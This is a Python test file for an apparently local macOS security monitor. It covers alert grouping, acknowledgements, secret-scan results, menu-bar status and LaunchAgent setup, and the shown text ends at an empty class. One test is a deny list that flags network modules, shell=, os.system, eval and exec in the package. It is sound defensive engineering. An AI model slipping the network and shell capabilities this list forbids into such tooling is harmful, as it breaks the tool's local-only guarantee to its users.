import contextlib
import io
import json
import plistlib
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import os
import subprocess
import sys
import time

from macwarden import core, developer
from macwarden.__main__ import main, view


BASE_TIME = 1_800_000_000


def event(key, severity="high", **values):
    return dict(
        key=key, severity=severity, title="Security alert", action="Check the source.",
        **values,
    )


class MonitorTests(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.directory = Path(temporary.name)

    def test_related_findings_share_one_card_and_a_higher_severity_reopens_an_acknowledged_one(self):
        from macwarden.report import write_report
        page = self.directory / "page.html"

        def overview(db):
            events, sources = view(db, ["scanner", "feed"])
            write_report(page, events, sources, BASE_TIME)
            return events, page.read_text(encoding="utf-8")

        with core.locked_state(self.directory / "state") as db:
            core.record_snapshot(db, "scanner", [event("mac", correlation="shared", detail="first")], BASE_TIME)
            core.record_snapshot(db, "feed", [event("tenant", correlation="shared")], BASE_TIME)
            events, body = overview(db)
            self.assertEqual(len(events), 2)
            self.assertEqual(body.count('<details class="urgent" open>'), 1)
            self.assertIn('<span class="count">feed, scanner · 2 findings</span>', body)
            with db:
                db.execute("UPDATE events SET ack=1")
            self.assertEqual(overview(db)[0], [])
            # The same finding again changes nothing, a higher severity brings it back.
            core.record_snapshot(db, "scanner", [event("mac", correlation="shared")], BASE_TIME + 1)
            self.assertEqual(overview(db)[0], [])
            core.record_snapshot(db, "scanner", [event("mac", "critical", correlation="shared")], BASE_TIME + 2)
            events, body = overview(db)
            self.assertEqual([item["level"] for item in events], [40])
            self.assertIn("Critical", body)
            # A finding that disappeared and comes back is new again.
            with db:
                db.execute("UPDATE events SET ack=1")
            core.record_snapshot(db, "scanner", [], BASE_TIME + 3)
            core.record_snapshot(db, "scanner", [event("mac", correlation="shared")], BASE_TIME + 4)
            self.assertEqual(len(overview(db)[0]), 1)

    def test_an_unexpected_error_in_one_check_does_not_stop_the_others(self):
        def receiver(source):
            if source["name"] == "broken":
                raise KeyError("surprise")
            return [event("fine")]

        sources = [{"name": "broken", "kind": "dns", "interval_minutes": 10, "failure_after_minutes": 120},
                   {"name": "working", "kind": "dns", "interval_minutes": 10, "failure_after_minutes": 120}]
        with core.locked_state(self.directory) as db:
            self.assertEqual(core.poll(db, sources, BASE_TIME, force=True, receiver=receiver), ["broken"])
            rows = {row["name"]: row["error"] for row in db.execute("SELECT name, error FROM sources")}
            self.assertIn("Unexpected error in this check: KeyError", rows["broken"])
            self.assertIsNone(rows["working"])
            self.assertEqual(len(view(db, ["working"])[0]), 1)

    def test_failed_or_partial_scan_preserves_findings_and_warns_after_threshold(self):
        source = {"name": "packages", "interval_minutes": 10, "failure_after_minutes": 120}

        def broken(_source):
            raise RuntimeError("Database missing.")

        with core.locked_state(self.directory) as db:
            core.record_snapshot(db, "packages", [event("existing")], BASE_TIME)
            partial = [event("new", incomplete=True)]
            self.assertEqual(
                core.poll(db, [source], BASE_TIME + 1, force=True, receiver=lambda _source: partial), ["packages"]
            )
            core.poll(db, [source], BASE_TIME + 7201, force=True, receiver=broken)
            rows = db.execute("SELECT event_key FROM events WHERE active=1 ORDER BY event_key").fetchall()
            self.assertEqual([row["event_key"] for row in rows], ["existing", "new", "source-failed"])
            self.assertEqual(db.execute("SELECT last_success FROM sources").fetchone()[0], BASE_TIME)
            core.poll(db, [source], BASE_TIME + 7300, force=True, receiver=lambda _source: [])
            self.assertEqual(db.execute("SELECT count(*) FROM events WHERE active=1").fetchone()[0], 0)

    def test_local_notice_shows_each_urgent_incident_once_and_retries_after_failure(self):
        config = {"local_notify": True, "collectors": [{"name": "feed"}]}
        urgent = {"key": "a", "severity": "high", "title": "Urgent", "action": "Check."}
        quiet = {"key": "b", "severity": "medium", "title": "Quiet", "action": "Check."}
        shown = []

        def broken(*_):
            raise RuntimeError("no display")

        with core.locked_state(self.directory / "local") as db:
            core.record_snapshot(db, "feed", [urgent, quiet], 100)
            self.assertEqual(core.local_notify(db, {**config, "local_notify": False}, sender=lambda *a: shown.append(a)), 0)
            self.assertEqual(core.local_notify(db, config, sender=broken), 0)
            opened = []
            self.assertEqual(core.local_notify(db, config, sender=lambda *a: shown.append(a), opener=opened.append), 1)
            self.assertEqual(opened, [])
            self.assertEqual(core.local_notify(db, config, sender=lambda *a: shown.append(a)), 0)
            core.record_snapshot(db, "feed", [quiet], 200)
            core.record_snapshot(db, "feed", [urgent, quiet], 300)
            popup = {**config, "local_notify_open": True}
            self.assertEqual(core.local_notify(db, popup, report="x.html", sender=lambda *a: shown.append(a), opener=opened.append), 1)
            self.assertEqual(opened, ["x.html"])
        self.assertEqual(len(shown), 2)
        self.assertEqual(shown[0][0], "Macwarden: High severity")
        self.assertEqual(shown[0][1], "Urgent")
        self.assertEqual(shown[0][2], "Source feed. First: Check.")
        self.assertEqual(core._notice_text("[x] " + "a" * 300, 20), "Alert: [x] aaaaaaaaaaaaaaa…")
        self.assertNotIn("Quiet", str(shown))

    def test_package_stays_local_and_dependency_free(self):
        """The design rule as a test: standard library only, no shell, no network client, no dependencies."""
        import ast
        import tomllib
        root = Path(__file__).resolve().parents[1]
        modules = sorted((root / "macwarden").glob("*.py"))
        self.assertGreater(len(modules), 5)
        for module in modules:
            tree = ast.parse(module.read_text(encoding="utf-8"))
            for node in ast.walk(tree):
                names = []
                if isinstance(node, ast.Import):
                    names = [alias.name for alias in node.names]
                elif isinstance(node, ast.ImportFrom) and node.level == 0:
                    names = [node.module]
                for name in names:
                    self.assertIn(name.split(".")[0], sys.stdlib_module_names, f"{module.name} imports {name}")
                    # No network client either: the package itself never opens a connection.
                    self.assertNotIn(name.split(".")[0], {"socket", "ssl", "smtplib", "http", "ftplib", "asyncio"}, module.name)
                    self.assertNotEqual(name, "urllib.request", module.name)
                if isinstance(node, ast.keyword) and node.arg == "shell":
                    self.fail(f"{module.name} passes shell= to a subprocess")
                if isinstance(node, ast.Attribute) and node.attr in {"listen", "bind", "serve_forever"}:
                    self.fail(f"{module.name} uses .{node.attr}")
                if (isinstance(node, ast.Attribute) and node.attr in {"system", "popen"}
                        and isinstance(node.value, ast.Name) and node.value.id == "os"):
                    self.fail(f"{module.name} uses os.{node.attr}")
                if isinstance(node, ast.Name) and node.id in {"eval", "exec", "pickle", "socketserver"}:
                    self.fail(f"{module.name} uses {node.id}")
        project = tomllib.loads((root / "pyproject.toml").read_text(encoding="utf-8"))["project"]
        self.assertFalse(project.get("dependencies"))
        self.assertFalse(project.get("optional-dependencies"))

    def test_quick_run_checks_only_light_sources_before_they_are_due(self):
        sources = [
            {"kind": "dns", "name": "light", "interval_minutes": 60},
            {"kind": "gitleaks", "name": "heavy", "interval_minutes": 1440},
        ]
        called = []

        def receiver(source):
            called.append(source["name"])
            return []

        with core.locked_state(self.directory / "quick") as db:
            core.poll(db, sources, 1000, receiver=receiver)
            core.poll(db, sources, 1060, receiver=receiver)
            core.poll(db, sources, 1120, force_kinds=core.LIGHT_KINDS, receiver=receiver)
            core.poll(db, sources, 1180, force=True, receiver=receiver)
        self.assertEqual(called, ["light", "heavy", "light", "light", "heavy"])

    def test_secret_scan_only_looks_at_new_commits_between_full_scans(self):
        repo = self.directory / "repo"
        repo.mkdir()
        config = {"kind": "gitleaks", "name": "git", "path": str(repo), "_state_dir": str(self.directory / "mem")}
        (self.directory / "mem").mkdir()
        first, second = "a" * 40, "b" * 40
        calls = []

        def scan(_config, _tool, arguments, **_):
            calls.append(next(item for item in arguments if item.startswith("--log-opts=")))
            hits = [] if len(calls) > 1 else [{"File": "x.env", "RuleID": "generic-api-key", "StartLine": 3, "Fingerprint": "f1"}]
            code = developer.FINDINGS_EXIT if hits else 0
            return subprocess.CompletedProcess([], code, stdout=json.dumps(hits).encode(), stderr=b"")

        with patch.object(developer, "_scan", side_effect=scan), patch.object(developer, "_git_known", return_value=True):
            with patch.object(developer, "_git_tips", return_value={first}):
                found = developer.collect(config)
                again = developer.collect(config)
            with patch.object(developer, "_git_tips", return_value={second}):
                later = developer.collect(config)
            with patch.object(developer, "_git_tips", return_value={second}), patch.object(developer.time, "time", return_value=time.time() + 8 * 86400):
                developer.collect(config)
        self.assertEqual(len(found), 1)
        self.assertEqual([item["key"] for item in again], [item["key"] for item in found])
        self.assertEqual([item["key"] for item in later], [item["key"] for item in found])
        self.assertEqual(len(calls), 3)
        self.assertNotIn("--not", calls[0])
        self.assertTrue(calls[1].endswith(" --not " + first))
        self.assertNotIn("--not", calls[2])
        # Many places in one repository are one finding, so a cloned project with test keys is one acknowledgement.
        many = [{"File": f"src/{name}", "RuleID": "github-pat", "StartLine": line, "Fingerprint": f"{name}{line}"}
                for name, line in (("api.py", 1), ("api.py", 2), ("app.js", 9))]
        report = subprocess.CompletedProcess([], developer.FINDINGS_EXIT, stdout=json.dumps(many).encode(), stderr=b"")
        other = {**config, "name": "git-other"}
        with patch.object(developer, "_scan", return_value=report), patch.object(developer, "_git_tips", return_value={first}):
            merged = developer.collect(other)
        self.assertEqual([(item["severity"], item["detail"]) for item in merged],
                         [("high", "3 places in 2 files, most of them in api.py (2), app.js (1).")])
        # A data file that only looks like keys can be left out, by its path in the repository.
        quiet = {**config, "name": "git-quiet", "ignore_files": ["src/api.py"]}
        with patch.object(developer, "_scan", return_value=report), patch.object(developer, "_git_tips", return_value={first}):
            self.assertEqual([item["detail"] for item in developer.collect(quiet)], ["github-pat · app.js:9"])
        # A rule that only guesses is not urgent, and fields that are keys in name only are left out altogether.
        guesses = [
            {"File": "ls.json", "RuleID": "generic-api-key", "StartLine": 14, "Fingerprint": "g1", "Match": '"encryptedCredential": "REDACTED"'},
            {"File": "ls.json", "RuleID": "generic-api-key", "StartLine": 20, "Fingerprint": "g2", "Match": '"customizedCheckpointKey": "REDACTED"'},
            {"File": "own.json", "RuleID": "generic-api-key", "StartLine": 3, "Fingerprint": "g3", "Match": "recordId = 'REDACTED'"},
            {"File": "app.env", "RuleID": "generic-api-key", "StartLine": 2, "Fingerprint": "g4", "Match": 'api_key="REDACTED"'},
            {"File": "vars.tf", "RuleID": "generic-api-key", "StartLine": 5, "Fingerprint": "g5", "Match": 'sp_client_id = "REDACTED" # dev'},
            {"File": "pat.py", "RuleID": "generic-api-key", "StartLine": 6, "Fingerprint": "g6", "Match": '# tokenId = "REDACTED"'},
            {"File": "web.js", "RuleID": "generic-api-key", "StartLine": 7, "Fingerprint": "g7", "Match": "({ instrumentationKey: 'REDACTED' })"},
        ]
        # Gitleaks logs an error when it cannot build web links for an Azure DevOps remote. The scan is complete all the same.
        noise = b'10:15AM ERR skipping finding links: unable to parse remote URL error="unable to parse remote URL"\n'
        report = subprocess.CompletedProcess([], developer.FINDINGS_EXIT, stdout=json.dumps(guesses).encode(), stderr=noise)
        guessing = {**config, "name": "git-guess", "ignore_fields": ["recordId"]}
        with patch.object(developer, "_scan", return_value=report), patch.object(developer, "_git_tips", return_value={first}):
            self.assertEqual([(item["severity"], item["title"], item["detail"]) for item in developer.collect(guessing)],
                             [("medium", "Possible secret found", "generic-api-key · app.env:2")])

    def test_status_file_feeds_the_menu_bar_item(self):
        from macwarden import menubar
        from macwarden.report import write_status
        state = self.directory / "state"
        state.mkdir()
        launcher = "/tmp/Plugin Folder/macwarden.15s.sh"
        from macwarden._icons import IMAGES

        def title(output):
            return output.splitlines()[0]

        self.assertEqual(title(menubar.render(state, launcher)), f' | image="{IMAGES["stale"]}"')
        now = int(time.time())
        collectors = [{"kind": "dns", "name": "domain-mx", "interval_minutes": 60, "hostname": "company.example", "record_type": "MX"}]
        with core.locked_state(self.directory / "menu") as db:
            core.record_snapshot(db, "domain-mx", [], now)
            events, sources = view(db, ["domain-mx"])
            write_status(state / "status.json", events, sources, now, collectors=collectors)
            calm = menubar.render(state, launcher, now)
            core.record_snapshot(db, "domain-mx", [
                {"key": "k", "severity": "high", "title": "DNS | differs", "action": "Check."},
            ], now)
            events, sources = view(db, ["domain-mx"])
            write_status(state / "status.json", events, sources, now, collectors=collectors)
            alarm = menubar.render(state, launcher, now)
        self.assertEqual(title(calm), f' | image="{IMAGES["ok"]}"')
        # Healthy sources are only counted. The menu lists a source when something is wrong with it.
        self.assertIn("Sources: 1 of 1 healthy", calm)
        self.assertNotIn("company.example MX: healthy", calm)
        self.assertIn(f'Quick check | bash="{launcher}" param1="quick" terminal="false" refresh="true"', calm)
        self.assertIn(f'Full check | bash="{launcher}" param1="full"', calm)
        self.assertEqual(title(alarm), f'1 | image="{IMAGES["alarm"]}"')
        self.assertEqual(len(set(IMAGES.values())), 4)
        self.assertIn("High: DNS / differs (company.example MX)", alarm)
        self.assertEqual(sum(text.count("|") > 1 for text in alarm.splitlines()), 0)
        # Right after a pause, such as sleep, an old report is expected. The warning comes only when the
        # Mac has been awake long enough for a run and still none arrived.
        later = now + 3600
        self.assertNotIn("Is the agent still running?", menubar.render(state, launcher, later))
        for moment in range(later + 60, later + menubar.STALE_AFTER, 60):
            self.assertNotIn("Is the agent still running?", menubar.render(state, launcher, moment))
        self.assertIn("Is the agent still running?", menubar.render(state, launcher, later + menubar.STALE_AFTER + 60))
        (state / "menubar-seen").unlink()
        # A finished manual check is visible in the menu bar for a moment, a running one as long as it runs.
        (state / "manual-done").touch()
        done = menubar.render(state, launcher)
        self.assertEqual(title(done), f'1 checked | image="{IMAGES["alarm"]}"')
        self.assertIn("Checked just now, at ", done)
        self.assertNotIn("checked", title(menubar.render(state, launcher, int(time.time()) + 60)))
        (state / "manual-run").touch()
        self.assertIn(":arrow.triangle.2.circlepath: checking", title(menubar.render(state, launcher)))

    def test_scanners_are_not_started_when_others_could_have_replaced_them(self):
        tool = self.directory / "gitleaks"
        tool.write_text("#!/bin/sh\necho started\n", encoding="utf-8")
        tool.chmod(0o755)
        link = self.directory / "link"
        link.symlink_to(tool)
        self.assertEqual(developer._trusted(str(link), "gitleaks"), str(link))
        tool.chmod(0o757)
        with self.assertRaisesRegex(RuntimeError, "writable by others"):
            developer._trusted(str(link), "gitleaks")
        with self.assertRaisesRegex(RuntimeError, "writable by others"):
            developer._scan({"executable": str(tool)}, "gitleaks", ["version"], cwd=self.directory)
        tool.chmod(0o755)
        self.assertEqual(developer._scan({"executable": str(tool)}, "gitleaks", [], cwd=self.directory).stdout, b"started\n")
        with self.assertRaisesRegex(RuntimeError, "not found"):
            developer._trusted(str(self.directory / "missing"), "gitleaks")

    def test_tiles_are_grouped_by_importance_and_show_their_own_findings(self):
        from macwarden.report import write_report
        page = self.directory / "page.html"
        collectors = [
            {"kind": "dns", "name": "domain-mx", "interval_minutes": 60, "hostname": "company.example", "record_type": "MX"},
            {"kind": "homebrew", "name": "homebrew", "interval_minutes": 1440},
            {"kind": "open_ports", "name": "open-ports", "interval_minutes": 15},
            {"kind": "system_updates", "name": "system-updates", "interval_minutes": 60},
            {"kind": "gitleaks", "name": "git-shop", "interval_minutes": 1440, "path": "/x/shop", "priority": 1},
        ]
        names = [item["name"] for item in collectors]
        with core.locked_state(self.directory / "db") as db:
            for name in names:
                core.record_snapshot(db, name, [], BASE_TIME)
            core.record_snapshot(db, "system-updates", [{**event("update"), "title": "macOS update is waiting"}], BASE_TIME)
            core.record_snapshot(db, "open-ports", [{**event("port", "medium"), "title": "Program accepts connections"}], BASE_TIME)
            events, sources = view(db, names)
            write_report(page, events, sources, BASE_TIME, collectors=collectors)
        body = page.read_text(encoding="utf-8")
        tiles = body[body.index('id="sources"'):]
        order = [tiles.index(text) for text in (
            "Most important", "<h3>system-updates</h3>", "<h3>open-ports</h3>", "<h3>shop</h3>",
            "Important<span>", "<h3>homebrew</h3>", "Additional", "<h3>company.example MX</h3>",
        )]
        self.assertEqual(order, sorted(order))
        self.assertIn('state-error" tabindex="0"><header><span class="dot"></span><h3>system-updates</h3><span class="pill">1 urgent</span>', tiles)
        self.assertIn('<h3>open-ports</h3><span class="pill">1 open</span>', tiles)
        self.assertIn('<h3>homebrew</h3><span class="pill">Healthy</span>', tiles)
        # The card on hover explains the check and its schedule. Findings are listed once, above, not again here.
        self.assertNotIn("macOS update is waiting", tiles)
        self.assertIn('<div class="detail" role="note">', tiles)
        self.assertIn("so every listener is approved once", tiles)
        config = self.directory / "priority.json"
        config.write_text(json.dumps({"version": 1, "state_dir": str(self.directory / "s"),
                                      "collectors": [{"kind": "dns", "name": "d", "priority": 4}]}), encoding="utf-8")
        with self.assertRaisesRegex(ValueError, "priority"):
            core.parse_config(config)

    def test_menu_bar_and_overview_count_open_items_the_same_way(self):
        from macwarden import menubar
        from macwarden.report import write_report, write_status
        state = self.directory / "state"
        state.mkdir()
        package = lambda name, advisory, severity: {  # noqa: E731
            "key": name + advisory, "severity": severity, "title": "Known package vulnerability found",
            "action": "Update.", "detail": f"{name} · 1.0 · {advisory}",
        }
        signals = [
            package("libxml2", "OSV-1", "medium"), package("libxml2", "OSV-2", "medium"), package("jpeg-xl", "OSV-3", "medium"),
            package("libyaml", "OSV-4", "low"), package("libyaml", "OSV-5", "low"),
        ]
        with core.locked_state(self.directory / "db") as db:
            core.record_snapshot(db, "homebrew", signals, BASE_TIME)
            events, sources = view(db, ["homebrew"])
            write_report(state / "status.html", events, sources, BASE_TIME)
            write_status(state / "status.json", events, sources, BASE_TIME)
            import contextlib, io
            from macwarden.__main__ import print_view
            short, long = io.StringIO(), io.StringIO()
            with contextlib.redirect_stdout(short):
                print_view(events, sources)
            with contextlib.redirect_stdout(long):
                print_view(events, sources, fold=False)
        # The terminal folds many package findings of one kind too, and names the package with the most first.
        self.assertEqual(sum(text.startswith("  #") for text in long.getvalue().splitlines()), 5)
        self.assertEqual(sum(text.startswith("  #") for text in short.getvalue().splitlines()), 5)
        with core.locked_state(self.directory / "db") as db:
            core.record_snapshot(db, "homebrew", signals + [package("zlib", f"OSV-{n}", "medium") for n in range(6, 9)], BASE_TIME)
            more = view(db, ["homebrew"])
            folded = io.StringIO()
            with contextlib.redirect_stdout(folded):
                print_view(*more)
            core.record_snapshot(db, "homebrew", signals, BASE_TIME)
        lines = folded.getvalue().splitlines()
        self.assertIn("  Medium  homebrew  Known package vulnerability found · 6 findings in 3 packages", lines)
        self.assertEqual(lines[lines.index("       Update.") + 1], "         3  zlib 1.0")
        status = json.loads((state / "status.json").read_text(encoding="utf-8"))
        page = (state / "status.html").read_text(encoding="utf-8")
        # Five findings of one source at two severities are two rows, and both places say two.
        self.assertEqual(status["routine"], 2)
        self.assertEqual(status["headline"], "Nothing urgent. 2 items to work through.")
        self.assertIn(status["headline"], page)
        self.assertNotIn('<dt>No rush</dt>', page)
        self.assertIn('<span class="count">homebrew · 3 findings</span>', page)
        self.assertIn("<li>libxml2 <small>1.0</small>", page)
        menu = menubar.render(state, None, BASE_TIME)
        self.assertEqual(menu.count("2 items"), 1)
        self.assertNotIn("without urgency", menu)

    def test_enable_and_disable_set_up_agent_and_menu_bar_without_touching_an_existing_config(self):
        from macwarden import __main__ as cli
        from macwarden import menubar
        home = self.directory / "home"
        (home / "Applications" / "SwiftBar.app").mkdir(parents=True)
        state = home / "Library" / "Application Support" / "Macwarden"
        config = state / "monitor.json"
        repository = self.directory / "My Project"
        repository.mkdir()
        system = FakeSystem()
        # A plugin folder that was set earlier and no longer exists is replaced.
        system.preferences["PluginDirectory"] = str(self.directory / "no-longer-there")
        opened = []

        def switch_on(*extra):
            args = cli.build_parser().parse_args(
                ["--config", str(config), "enable", "--state-dir", str(state), "--no-homebrew", *extra]
            )
            # No scanner is "installed" here, so the result does not depend on the machine that runs the test.
            with patch.object(cli.sys, "platform", "darwin"), patch.object(cli.shutil, "which", return_value=None), \
                    contextlib.redirect_stdout(io.StringIO()) as output:
                # The fake service writes the first report as soon as it is loaded.
                system.on_bootstrap = lambda: (state / "status.json").write_text(
                    json.dumps({"generated": int(time.time()) + 5}), encoding="utf-8")
                self.assertEqual(cli.enable(args, run=system, home=home, pause=lambda _s: None, opener=opened.append), 0)
            return output.getvalue()

        text = switch_on()
        self.assertIn("Enabled.", text)
        document = json.loads(config.read_text(encoding="utf-8"))
        self.assertEqual(
            [source["kind"] for source in document["collectors"]],
            ["mac_inventory", "system_updates", "open_ports", "background_items", "trusted_certificates",
             "system_protection", "startup_files", "credential_files", "extensions", "backups"],
        )
        self.assertIs(document["local_notify"], True)
        plist = home / "Library" / "LaunchAgents" / "local.macwarden.plist"
        self.assertEqual(plist.stat().st_mode & 0o777, 0o600)
        agent = plistlib.loads(plist.read_bytes())
        self.assertNotIn("--no-notify", agent["ProgramArguments"])
        # macOS shows the file name of the program in System Settings, so it must not be the interpreter.
        self.assertEqual(Path(agent["ProgramArguments"][0]).name, "macwarden")
        # The start script gets the Macwarden icon, which System Settings shows next to the entry.
        self.assertEqual(system.icons[-1][1], agent["ProgramArguments"][0])
        self.assertTrue(system.icons[-1][0].endswith("macwarden.icns") and Path(system.icons[-1][0]).is_file())
        started = subprocess.run([agent["ProgramArguments"][0], "--version"], capture_output=True, text=True, cwd="/")
        self.assertEqual((started.returncode, started.stdout.split()[0]), (0, "macwarden"))
        self.assertEqual(system.loaded, True)
        self.assertEqual(opened, [state / "status.html"])
        folder = home / "Library" / "Macwarden-MenuBar"
        self.assertEqual(system.preferences["PluginDirectory"], str(folder))
        plugin = folder / menubar.PLUGIN_FILE
        self.assertTrue(os.access(plugin, os.X_OK))
        self.assertEqual(system.started, "SwiftBar")

        # The generated launcher really runs: first the display, then an immediate check, then the display again.
        (state / "status.json").unlink()
        shown = subprocess.run(["/bin/bash", str(plugin)], capture_output=True, text=True, check=True).stdout
        self.assertIn(" | image=", shown.splitlines()[0])
        self.assertIn(f'bash="{plugin}" param1="quick"', shown)
        subprocess.run(["/bin/bash", str(plugin), "quick"], capture_output=True, text=True, check=False)
        self.assertTrue((state / "status.html").is_file())
        self.assertFalse((state / "manual-run").exists())
        shown = subprocess.run(["/bin/bash", str(plugin)], capture_output=True, text=True, check=True).stdout
        # The real inventory of the machine running the tests may report findings, which puts a count
        # in front. What matters here is that the finished check is visible.
        self.assertIn("checked | image=", shown.splitlines()[0])
        self.assertIn("Open overview", shown)
        self.assertIn(" healthy", shown)

        # "Full check" returns at once and leaves the work to a background run, visible as "checking".
        (state / "manual-done").unlink()
        began = time.monotonic()
        subprocess.run(["/bin/bash", str(plugin), "full"], capture_output=True, text=True, check=True, timeout=20)
        self.assertLess(time.monotonic() - began, 5)
        for _ in range(300):
            if (state / "manual-done").exists() and not (state / "manual-run").exists():
                break
            time.sleep(0.2)
        else:
            self.fail("the background check did not finish")

        # Enabling a second time: the configuration stays, a repository is added, the service is reloaded.
        document["digest_interval_hours"] = 24
        config.write_text(json.dumps(document), encoding="utf-8")
        text = switch_on("--repo", str(repository), "--repo", str(repository))
        again = json.loads(config.read_text(encoding="utf-8"))
        self.assertEqual(again["digest_interval_hours"], 24)
        self.assertEqual(again["collectors"][-1], {
            "kind": "gitleaks", "name": "git-My-Project", "interval_minutes": 1440, "path": str(repository.resolve()),
        })
        self.assertIn("bootout", " ".join(system.calls))
        self.assertIn("My Project is already being checked.", switch_on("--repo", str(repository)))

        with patch.object(cli.sys, "platform", "darwin"), contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(cli.disable(run=system, home=home, pause=lambda _s: None), 0)
        self.assertFalse(plist.exists())
        self.assertFalse(plugin.exists())
        self.assertFalse(system.loaded)
        self.assertTrue(config.is_file())
        with contextlib.redirect_stderr(io.StringIO()) as errors:
            self.assertEqual(main(["enable"]) if sys.platform != "darwin" else 2, 2)
        if sys.platform != "darwin":
            self.assertIn("only on macOS", errors.getvalue())

    def test_domains_get_their_current_records_as_baseline(self):
        from macwarden.setup import add_sources
        config = self.directory / "monitor.json"
        config.write_text(json.dumps({"version": 1, "state_dir": str(self.directory / "state"), "collectors": [
            {"kind": "open_ports", "name": "open-ports"},
        ]}), encoding="utf-8")
        answers = {("company.example", "MX"): ["10 mail.company.example"], ("company.example", "NS"): []}
        added, skipped = add_sources(config, domains=["Company.Example.", "company.example"], lookup=lambda host, kind: answers[(host, kind)])
        self.assertEqual(added, ["domain-company-example-mx"])
        self.assertEqual(len(skipped), 2)
        self.assertIn("Baseline for MX of company.example: 10 mail.company.example.", skipped[0])
        self.assertIn("no NS record", skipped[1])
        source = core.parse_config(config)[0]["collectors"][-1]
        self.assertEqual((source["hostname"], source["record_type"], source["expected"]), ("company.example", "MX", ["10 mail.company.example"]))
        self.assertEqual(add_sources(config, domains=["company.example"], lookup=lambda host, kind: answers[(host, kind)])[0], [])

    def test_manual_check_waits_once_for_a_running_pass_and_clears_its_marker(self):
        from macwarden.__main__ import manual_check
        state = self.directory / "state"
        config = {"collectors": [{"kind": "open_ports", "name": "q", "interval_minutes": 15}]}
        waits = []
        with core.locked_state(state):
            with self.assertRaises(core.Busy):
                manual_check(config, state, pause=waits.append)
        self.assertEqual(waits, [20])
        self.assertFalse((state / "manual-run").exists())

    def test_removed_source_no_longer_appears(self):
        with core.locked_state(self.directory) as db:
            core.record_snapshot(db, "removed-source", [event("old")], BASE_TIME)
            core.record_snapshot(db, "Status/removed-source", [event("failure")], BASE_TIME)
            core.record_snapshot(db, "active-source", [event("new")], BASE_TIME)
            self.assertEqual(len(view(db, ["active-source"])[0]), 1)
            self.assertEqual(len(view(db, ["active-source"], show_all=True)[0]), 3)
            import contextlib, io
            from macwarden.__main__ import print_view
            printed = io.StringIO()
            with contextlib.redirect_stdout(printed):
                print_view(*view(db, ["active-source"], show_all=True))
        # The history names what a removed source found last and says that it is no longer open.
        lines = [text for text in printed.getvalue().splitlines() if text.startswith("  #")]
        self.assertEqual([text.endswith(" · source removed") for text in lines], ["removed-source" in text for text in lines])
        self.assertEqual(sum("removed-source" in text for text in lines), 2)

    def test_start_profile_and_staging_are_offline_and_do_not_overwrite_config(self):
        from macwarden.setup import init_config, stage_agent
        state = self.directory / "Application Support" / "Macwarden"
        repository = self.directory / "project"
        repository.mkdir()
        lockfile = repository / "package-lock.json"
        lockfile.write_text("{}", encoding="utf-8")
        config = state / "monitor.json"
        init_config(config, state, repositories=[str(repository)], lockfiles=[str(lockfile)], homebrew=True)
        with self.assertRaisesRegex(ValueError, "already exists"):
            init_config(config, state)
        self.assertEqual(stage_agent(config, state, preview=True), stage_agent(config, state, preview=True))
        document = json.loads(config.read_text(encoding="utf-8"))
        self.assertEqual([source["kind"] for source in document["collectors"]], ["osv", "gitleaks", "homebrew"])
        agent = plistlib.loads((state / "local.macwarden.plist").read_bytes())
        runtime = Path(agent["WorkingDirectory"])
        self.assertTrue((runtime / "macwarden" / "__main__.py").is_file())
        self.assertIn("--no-notify", agent["ProgramArguments"])
        self.assertIn(str(state / "status.html"), agent["ProgramArguments"])
        self.assertIn(str(config), agent["ProgramArguments"])
        self.assertNotIn("EnvironmentVariables", agent)
        # A changed program copy is noticed the next time the service is prepared.
        (runtime / "macwarden" / "core.py").write_text("changed", encoding="utf-8")
        with self.assertRaisesRegex(ValueError, "was modified"):
            stage_agent(config, state)

    def test_cli_run_and_ack_refresh_the_overview_and_enable_drops_retired_sources(self):
        from macwarden.setup import drop_retired
        agents = self.directory / "LaunchAgents"
        agents.mkdir()
        config = self.directory / "monitor.json"
        state = self.directory / "state"
        report = state / "status.html"
        document = {
            "version": 1, "state_dir": str(state),
            "collectors": [{"kind": "background_items", "name": "items", "folders": [str(agents)]}],
        }
        config.write_text(json.dumps(document), encoding="utf-8")
        run = ["--config", str(config), "run", "--force", "--no-notify", "--html", str(report)]
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()) as errors:
            self.assertEqual(main(run), 0)
            (agents / "com.unknown.helper.plist").write_bytes(plistlib.dumps({"Label": "com.unknown.helper", "Program": "/private/tmp/x"}))
            self.assertEqual(main(run), 0)
            body = report.read_text(encoding="utf-8")
            self.assertEqual(body.count('<span class="what">New background item</span>'), 1)
            self.assertIn("com.unknown.helper starts /private/tmp/x", body)
            self.assertEqual(main(["--config", str(config), "ack", "1"]), 0)
            # Acknowledging rewrites the overview and the state file for the menu bar right away.
            self.assertNotIn("New background item", report.read_text(encoding="utf-8"))
            self.assertIn('<h3>items</h3><span class="pill">Healthy</span>', report.read_text(encoding="utf-8"))
            self.assertEqual(json.loads((state / "status.json").read_text(encoding="utf-8"))["routine"], 0)
            self.assertEqual(main(["--config", str(config), "ack", "99"]), 2)
            # A source kind from an earlier version stops every command with a hint, and "enable" removes it.
            document["collectors"].append({"kind": "event_file", "name": "external-alerts", "path": "/x"})
            config.write_text(json.dumps(document), encoding="utf-8")
            self.assertEqual(main(["--config", str(config), "status"]), 2)
            self.assertIn("no longer exists. Run: macwarden enable", errors.getvalue())
            self.assertEqual(drop_retired(config), ["external-alerts"])
            self.assertEqual(drop_retired(config), [])
            self.assertEqual(main(["--config", str(config), "status"]), 0)


class FakeSystem:
    """Stands in for launchctl and defaults. Remembers whether the service is loaded."""

    def __init__(self):
        self.loaded = False
        self.calls = []
        self.preferences = {}
        self.icons = []
        self.on_bootstrap = None

    def __call__(self, command, timeout=30):
        self.calls.append(" ".join(command))
        program, action = Path(command[0]).name, command[1]
        code, output = 0, ""
        if program == "launchctl":
            if action == "print":
                code = 0 if self.loaded else 113
            elif action == "bootout":
                self.loaded = False
            elif action == "bootstrap":
                if self.loaded or not Path(command[3]).is_file():
                    code = 5
                else:
                    self.loaded = True
                    if self.on_bootstrap:
                        self.on_bootstrap()
        elif program == "defaults":
            if action == "read":
                output = self.preferences.get(command[3], "")
                code = 0 if output else 1
            else:
                self.preferences[command[3]] = command[5]
        elif program == "osascript":
            self.icons.append(tuple(command[-2:]))
            output = "true"
        elif program == "pgrep":
            code = 1
        elif program == "open":
            self.started = command[-1]
        else:
            raise AssertionError(command)
        return subprocess.CompletedProcess(command, code, output + "\n" if output else "", "")


class SourceTests(unittest.TestCase):
